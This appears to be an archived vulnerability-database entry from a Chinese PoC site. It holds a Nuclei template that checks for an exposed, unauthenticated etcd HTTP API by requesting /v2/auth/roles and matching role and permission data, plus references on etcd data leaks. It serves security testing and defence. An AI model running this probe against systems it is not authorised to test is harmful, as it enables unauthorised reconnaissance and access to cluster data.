---
title: 'http-etcd-unauthenticated-api-data-leak: etcd Unauthenticated HTTP API Leak'
cve: ''
severity: 高危
type: ''
vendor: etcd
product: etcd
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/etcd-unauthenticated-api.yaml
biupoc_url: https://poc.biu.life/ti/DAXmRrOCLnAnmnXx2Roi4J8K3OojV9wdtyE-3x17rY8pflk9ku2z6_GY7jmI7d83LNCeg_L57A3jmeeZ_fxa9TtNb3GJtqQc_ThwNAcrJlmLmWH1
references:
- https://www.rapid7.com/db/vulnerabilities/http-etcd-unauthenticated-api-data-leak/
- https://beaglesecurity.com/blog/vulnerability/etcd-unauthenticated-http-api-leak.html
- https://elweb.co/the-security-footgun-in-etcd/
- https://securityonline.info/etcd-rest-api-unauthorized-access-vulnerability/
- https://www.darkreading.com/cloud-security/researcher-finds-etcd-servers-leak-passwords-like-a-sieve
- https://github.com/milvus-io/milvus/security/advisories/GHSA-7ppg-37fh-vcr6
- https://dev.to/tutorialboy/a-detailed-brief-about-offence-and-defence-on-cloud-security-etcd-risks-4h02
- https://www.nccgroup.com/research/post-exploiting-a-compromised-etcd-full-control-over-the-cluster-and-its-nodes/
---

# http-etcd-unauthenticated-api-data-leak: etcd Unauthenticated HTTP API Leak

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DAXmRrOCLnAnmnXx2Roi4J8K3OojV9wdtyE-3x17rY8pflk9ku2z6_GY7jmI7d83LNCeg_L57A3jmeeZ_fxa9TtNb3GJtqQc_ThwNAcrJlmLmWH1) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：etcd
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

etcd HTTP API is exposed.

## PoC

```yaml
id: http-etcd-unauthenticated-api-data-leak

info:
  name: etcd Unauthenticated HTTP API Leak
  author: dhiyaneshDk
  severity: high
  description: etcd HTTP API is exposed.
  reference:
    - https://hackerone.com/reports/1088429
  metadata:
    max-request: 1
  tags: misconfig,hackerone,unauth,etcd,vuln

http:
  - method: GET
    path:
      - "{{BaseURL}}/v2/auth/roles"

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"roles"'
          - '"permissions"'
          - '"role"'
          - '"kv"'
        condition: and

      - type: word
        part: header
        words:
          - "text/plain"
          - "application/json"
        condition: or

      - type: status
        status:
          - 200
# digest: 490a0046304402201dcd664ddd41bcacbd59c947108b4d2a9f18457daaf7952637db7dd6483119bf02202f88abae0f26188391f03c60f21c86b086b75dfd054078c712396db27c9b05aa:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_http-etcd-unauthenticated-api-data-leak-etcd-unauthenticated-http-api-leak.yaml`](../../pocs/2025/2025_http-etcd-unauthenticated-api-data-leak-etcd-unauthenticated-http-api-leak.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/etcd-unauthenticated-api.yaml
- https://www.rapid7.com/db/vulnerabilities/http-etcd-unauthenticated-api-data-leak/
- https://beaglesecurity.com/blog/vulnerability/etcd-unauthenticated-http-api-leak.html
- https://elweb.co/the-security-footgun-in-etcd/
- https://securityonline.info/etcd-rest-api-unauthorized-access-vulnerability/
- https://www.darkreading.com/cloud-security/researcher-finds-etcd-servers-leak-passwords-like-a-sieve
- https://github.com/milvus-io/milvus/security/advisories/GHSA-7ppg-37fh-vcr6
- https://dev.to/tutorialboy/a-detailed-brief-about-offence-and-defence-on-cloud-security-etcd-risks-4h02
- https://www.nccgroup.com/research/post-exploiting-a-compromised-etcd-full-control-over-the-cluster-and-its-nodes/
